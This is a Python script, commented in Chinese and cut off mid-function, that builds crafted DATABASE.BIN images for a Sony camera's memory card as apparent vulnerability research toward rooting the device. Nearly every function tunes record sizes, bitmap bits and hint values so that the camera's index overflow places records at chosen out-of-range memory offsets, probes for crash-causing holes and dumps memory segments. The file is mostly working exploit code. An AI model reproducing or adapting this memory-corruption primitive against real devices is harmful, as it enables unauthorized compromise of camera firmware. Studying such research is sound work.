#!/usr/bin/env python3
"""卡系列构造器 — 每张卡一个函数; 构建即自动落台账 (时间戳+全参数).

用法: python3 build_cards.py H            # 构造 + 写卡 + 验证 + 弹出 + 落台账
      python3 build_cards.py H --build-only  # 只构造文件 + 落台账
"""
import sys, struct, hashlib, subprocess
from datetime import datetime

sys.path.insert(0, "/home/choco/Downloads/20261009sony7c2/final/a7m5-re/report/2026-11-10-root-vuln/sidb/e2e")
import gen_db

W = "/home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card"
CARD = "/run/media/choco/C08A-508A/PRIVATE/DATABASE/DATABASE.BIN"
LOG = f"{W}/MACHINE-LOG.md"

def put16(b, o, v): b[o:o+2] = struct.pack('<H', v)
def put32(b, o, v): b[o:o+4] = struct.pack('<I', v)

def base_img(R, count, bitmap_bits, root_type=2, hint=0):
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    put16(img, gen_db.OFF_VER, 1); put32(img, gen_db.OFF_SIZE, gen_db.FILESIZE)
    put32(img, gen_db.OFF_RECSIZE, R); put32(img, gen_db.OFF_PAYLOAD, 0x90)
    put32(img, gen_db.OFF_STRBLK, 0x95); put32(img, gen_db.OFF_BINBLK, 0x1000); put32(img, gen_db.OFF_ARRBLK, 0x1000)
    put32(img, gen_db.OFF_COUNT, count); put32(img, gen_db.HINT, hint)
    root = gen_db.REC_BASE
    img[root] = 0; put16(img, root+4, 2); img[root+6] = 0x08; img[root+7] = root_type
    put16(img, root+0x0E, 4)
    put16(img, root+0x50, 0); put16(img, root+0x52, 0)
    put16(img, root+0x54, 0); put16(img, root+0x56, 0)
    img[root+0x5C] = 0
    for bit in bitmap_bits:
        img[gen_db.BITMAP + (bit >> 3)] |= 1 << (bit & 7)
    put16(img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i * 0x400
        put32(img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),
                     (gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        put32(img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

def log_append(text):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG, "a") as f:
        f.write(f"\n### [{ts}] {text}\n")

# ============ 卡定义 (每张卡永久留痕) ============
def H():
    R = 0x7effdb; count = 5; bits = [0, 2, 3, 4]
    img = base_img(R, count, bits)
    return img, dict(R=R, count=count, bitmap=bits, idx1落点=hex(0x10000+R),
                     目的="单记录原语验证: 位图预置 bit0,2,3,4 (bit1 唯一空) → 相机只能建 idx1; R 安全池内值")

def I():
    # 位图预置位作为落点探测器: 相机扫描置位记录时读 pool+idx*R → 洞=SIGSEGV
    # R=0x1001 (4KB 步进), idx=58368 → 落点 0xE48D168 (229MB 未知区)
    R = 0x1001; count = 2; bits = [0, 58368]
    img = base_img(R, count, bits)
    p = 0x10000 + 58368 * R
    return img, dict(R=hex(R), count=count, bitmap=bits, 探测落点=hex(p),
                     目的="位图预置位=落点探测器测试: 死=229MB洞被读+探测器成立; 活=相机不扫置位记录")

def J():
    # 完整布局 + R=0x1001 (池内小步进) → 验证相机重建对 R 的敏感性
    # 池内 idx 搜索: idx = (target-0x10000)*R^-1 mod 2^32 < 131072 (ref 17位)
    R = 0x1001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 65535 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set())
    IDX_STR, so = find_idx({0, 1, IDX_PATH})
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR) + 1, [0, IDX_PATH, IDX_STR]))
    # 补字符串记录 (卡B同式)
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    # 根记录 ref
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH)
    struct.pack_into('<H', img, root+0x52, IDX_STR)
    # 重算校验
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img), dict(R=hex(R), IDX_PATH=f"{IDX_PATH}→{po:#x}", IDX_STR=f"{IDX_STR}→{so:#x}",
                             count=max(IDX_PATH, IDX_STR)+1,
                             目的="完整布局+R=0x1001: 验证重建对R敏感性; 若重建→落点R,2R,3R,4R池内安全→任意R可用")

def H2():
    R = 0x7effdb; count = 6; bits = [0, 2, 3, 4, 5]
    img = base_img(R, count, bits)
    return img, dict(R=R, count=count, bitmap=bits, idx1落点=hex(0x10000+R),
                     目的="卡H变体: 多预置一位再测 (若 H 因校验失败不建记录则试此)")


def K():
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set())
    IDX_STR, so = find_idx({0, 1, IDX_PATH})
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR) + 1, [0, IDX_PATH, IDX_STR]))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img), dict(R=hex(R), 落点=[hex(0x10000+i*R) for i in (1,2,3,4)],
                             IDX_PATH=f"{IDX_PATH}→{po:#x}", IDX_STR=f"{IDX_STR}→{so:#x}",
                             目的="flush跨度上探: 4落点9/18/27/36MB安全, 跨度[0,45MB]; 活→映射≥45MB; 死→洞在40-45MB")
def L():
    R = 0xB00001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set())
    IDX_STR, so = find_idx({0, 1, IDX_PATH})
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR) + 1, [0, IDX_PATH, IDX_STR]))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img), dict(R=hex(R), 落点=[hex(0x10000+i*R) for i in (1,2,3,4)],
                             IDX_PATH=f"{IDX_PATH}→{po:#x}", IDX_STR=f"{IDX_STR}→{so:#x}",
                             目的="跨度上探55MB: 4落点11/22/33/44MB(44<45已证安全); 活→映射≥55MB; 死→洞在45-55MB")
def M():
    R = 0x4000001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set())
    IDX_STR, so = find_idx({0, 1, IDX_PATH})
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR) + 1, [0, IDX_PATH, IDX_STR]))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img), dict(R=hex(R), 落点=[hex(0x10000+i*R) for i in (1,2,3,4)],
                             IDX_PATH=f"{IDX_PATH}→{po:#x}", IDX_STR=f"{IDX_STR}→{so:#x}",
                             目的="跳洞盲探: 4落点64/128/192/256MB(全在洞后); 死机=落点有洞或flush跨洞; 注意相机屏幕状态")

def N():
    # 跨洞转储: R=0x900001(Load验证OK) + 预置 idx1..14 → 相机建 idx15-18 → 远端落点
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(1, 15)))  # 避开预置段
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(1, 15)))
    bits = [0] + list(range(1, 15)) + [IDX_PATH, IDX_STR]
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 18) + 1, bits))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (15,16,17,18)]
    return bytes(img), dict(R=hex(R), 预置="idx1..14", 相机落点=[hex(p) for p in pts],
                             落点MB=[p//0x100000 for p in pts],
                             目的="跨洞转储: 相机建idx15-18落远端, flush只写脏区段(根区+远端), 不经45-55MB洞")
def N2():
    # 跨洞转储: R=0x900001(Load验证OK) + 预置 idx1..14 → 相机建 idx15-18 → 远端落点
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(1, 27)))  # 避开预置段
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(1, 27)))
    bits = [0] + list(range(1, 27)) + [IDX_PATH, IDX_STR]
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 30) + 1, bits))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (27,28,29,30)]
    return bytes(img), dict(R=hex(R), 预置="idx1..14", 相机落点=[hex(p) for p in pts],
                             落点MB=[p//0x100000 for p in pts],
                             目的="大步跳探: 相机建idx27-30落243-279MB段, flush转储该36MB段")

def N3():
    # 8段探测: 8 clip × 4记录, 位图开 8 个窗口 (idx 连续4空位), 段独立成败
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    # 窗口: idx 起点 → 落点段 (脚本算)
    windows = [27, 59, 91, 123, 155, 187, 219, 251]
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    preset = set()
    for w in windows:
        preset |= set(range(w, w+4))  # 窗口内的 4 位是空的 (不预置)
    # 预置 1..258 除窗口
    allbits = [0] + [i for i in range(1, 259) if i not in preset]
    IDX_PATH, po = find_idx(set(allbits) | preset)
    IDX_STR, so = find_idx({0, IDX_PATH} | set(allbits) | preset)
    allbits += [IDX_PATH, IDX_STR]
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 258) + 1, allbits))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = {w: hex(0x10000 + w*R) for w in windows}
    return bytes(img), dict(R=hex(R), 窗口落点=pts, clips=8,
                             目的="8段并发探测: 8clip×4记录落8窗口段, 段独立成败(相机catch SIGSEGV), 一张卡收8段地图")
def N4():
    # 段探测 531-558MB: 相机建 idx59-62
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(1, 59)))  # 避开预置段
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(1, 59)))
    bits = [0] + list(range(1, 59)) + [IDX_PATH, IDX_STR]
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 30) + 1, bits))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (59,60,61,62)]
    return bytes(img), dict(R=hex(R), 预置="idx1..58", 相机落点=[hex(p) for p in pts],
                             落点MB=[p//0x100000 for p in pts],
                             目的="段探测531-558MB: 相机建idx59-62; 兼测预置58位的Load容忍; 活+不建=段有洞(温和); 活+文件涨=段映射+转储")

def O():
    # hint 跳段: HINT=59 → FindNextIndex 从 idx59 扫 → 相机建 59-62 → 落 531-558MB, 零预置
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(59, 63)))
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(59, 63)))
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 62) + 1, [0, IDX_PATH, IDX_STR], hint=59))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (59,60,61,62)]
    return bytes(img), dict(R=hex(R), hint=59, 预置="无", 相机落点=[hex(p) for p in pts],
                             目的="hint跳段探531-558MB: HINT=59让相机直接从idx59建, 零预置绕过Load容忍上限")
def P():
    # hint 跳段: HINT=59 → FindNextIndex 从 idx59 扫 → 相机建 59-62 → 落 531-558MB, 零预置
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(111, 115)))
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(111, 115)))
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 62) + 1, [0, IDX_PATH, IDX_STR], hint=111))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (111,112,113,114)]
    return bytes(img), dict(R=hex(R), hint=111, 预置="无", 相机落点=[hex(p) for p in pts],
                             目的="1clip环境探1GB段: hint=111落1GB; 媒体区缩小回161MB后库区应在几百MB-4GB内")
def Q():
    # hint 跳段: HINT=59 → FindNextIndex 从 idx59 扫 → 相机建 59-62 → 落 531-558MB, 零预置
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(222, 226)))
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(222, 226)))
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 62) + 1, [0, IDX_PATH, IDX_STR], hint=222))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
